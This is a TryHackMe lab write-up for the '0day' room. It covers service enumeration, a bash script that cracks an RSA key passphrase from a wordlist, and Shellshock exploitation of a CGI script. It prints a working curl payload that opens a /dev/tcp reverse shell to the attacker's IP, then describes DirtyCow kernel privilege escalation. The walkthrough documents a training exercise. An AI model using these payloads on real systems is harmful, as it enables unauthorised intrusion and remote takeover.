---

title: 0day
---

{% raw %}

# 0day Writeup TryHackMe

<script src="https://tryhackme.com/badge/t/e8461900c0f93514be45432d2b0c91d066f766fa08efd9e15fb81297cda70df69d48b18d22a92f32987a53c1733e3ca4?theme=dark"></script>

[Room Link](https://tryhackme.com/room/0day) | [Back to index](https://whitecapp.github.io/Wcap/writeups/)

## 0 Overview

This room explores a classic Linux exploitation scenario involving a Shellshock vulnerability in a CGI script for initial access, and privilege escalation through a vulnerable kernel (DirtyCow).

## 1 Services Enumeration

```bash
sudo nmap -sS -sC -sV -oN nmap.txt 0day.thm
```

```bash
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 6.6.1p1 Ubuntu 2ubuntu2.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   1024 57:20:82:3c:62:aa:8f:42:23:c0:b8:93:99:6f:49:9c (DSA)
|   2048 4c:40:db:32:64:0d:11:0c:ef:4f:b8:5b:73:9b:c7:6b (RSA)
|   256 f7:6f:78:d5:83:52:a6:4d:da:21:3c:55:47:b7:2d:6d (ECDSA)
|_  256 a5:b4:f0:84:b6:a7:8d:eb:0a:9d:3e:74:37:33:65:16 (ED25519)
80/tcp open  http    Apache httpd 2.4.7 ((Ubuntu))
|_http-server-header: Apache/2.4.7 (Ubuntu)
|_http-title: 0day
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

## 2 Foothold

### 2.1 Enumeration

Port 80 contains the room creator's social links. Analysis with `dirsearch -u http://0day.thm` gives the following accessible URIs:

```bash
301   300B   http://0day.thm/js    -> REDIRECTS TO: http://0day.thm/js/
301   303B   http://0day.thm/admin    -> REDIRECTS TO: http://0day.thm/admin/
200     0B   http://0day.thm/admin/
200     0B   http://0day.thm/admin/index.html
301   304B   http://0day.thm/backup    -> REDIRECTS TO: http://0day.thm/backup/
200     1KB  http://0day.thm/backup/
403   283B   http://0day.thm/cgi-bin/
301   305B   http://0day.thm/cgi-bin    -> REDIRECTS TO: http://0day.thm/cgi-bin/
200    13B   http://0day.thm/cgi-bin/test.cgi
301   301B   http://0day.thm/css    -> REDIRECTS TO: http://0day.thm/css/
301   301B   http://0day.thm/img    -> REDIRECTS TO: http://0day.thm/img/
200   448B   http://0day.thm/js/
200    38B   http://0day.thm/robots.txt
301   304B   http://0day.thm/secret    -> REDIRECTS TO: http://0day.thm/secret/
200    97B   http://0day.thm/secret/
200     0B   http://0day.thm/uploads/
301   305B   http://0day.thm/uploads    -> REDIRECTS TO: http://0day.thm/uploads/
```

`/backup` folder contains an encrypted RSA key, which is crackable using `rockyou.txt`:

```bash
#!/bin/bash

KEY="$1"
WORDLIST="$2"

while IFS= read -r pass; do
    if openssl rsa -in "$KEY" -passin "pass:$pass" -noout -check >/dev/null 2>&1; then
        echo "[+] PASSPHRASE FOUND: $pass"
        exit 0
    fi
done < "$WORDLIST"

exit 1
```

![](./images/Screenshot%20from%202026-12-18%2022-53-18.png)

However, I could not find any usage of it (neither root or ryan users are accessible via ssh using that key).

`/cgi-bin/test.cgi` page prints 'Hello World!'. The old Apache version suggest that this cgi-bin path may be vulnerable to *Shellshock* (CVE-2014-6271). After some researches I found the working payload for RCE:

```bash
curl -A "() { :; }; echo; <command>" http://0day.thm/cgi-bin/test.cgi
```

*Note: every tool invoked in 'command' must be called with its absolute path*.

### 2.2 Shellshock Exploitation

Exploiting shellshock permits a working reverse shell: start a reverse listener using `nc -lvnp 4444`, then on another terminal:

```bash
curl -A "() { :; }; echo; /usr/bin/nohup /bin/bash -c '/bin/bash -i >& /dev/tcp/<LOCAL IP>/4444 0>&1'" http://0day.thm/cgi-bin/test.cgi
```

![](./images/2026-12-18_23-17.png)

## 3 Privilege Escalation

### 3.1 User Flag

`/home` folder contains `/ryan` directory, which is world accessible. Thus it is possible to get the first flag:

![](./images/2026-12-18_23-24.png)

### 3.2 Root Flag

`uname -a` command shows that this is an old linux distribution; also the hint given by the room creator implicitly suggests to search for kernel vulnerabilities. 
The first thing I tried was *DirtyCow* (CVE 2016-5195, arbitrary file write): I downloaded the exploit from [GitHub](https://github.com/dirtycow/dirtycow.github.io/blob/master/dirtyc0w.c), then compiled it using an Ubuntu 14.04 docker (same build environment as the target machine) and transfered the binary via http. Finally, I confirmed the exposure via this test:

![](./images/2026-12-18_23-47.png)

I then downloaded [cowroot](https://gist.githubusercontent.com/rverton/e9d4ff65d703a9084e85fa9df083c679/raw/9b1b5053e72a58b40b28d6799cf7979c53480715/cowroot.c), compiled and transfered it the same way as dirtyc0w; finally I obtained a root shell:

![](./images/2026-12-18_23-52.png)
{% endraw %}
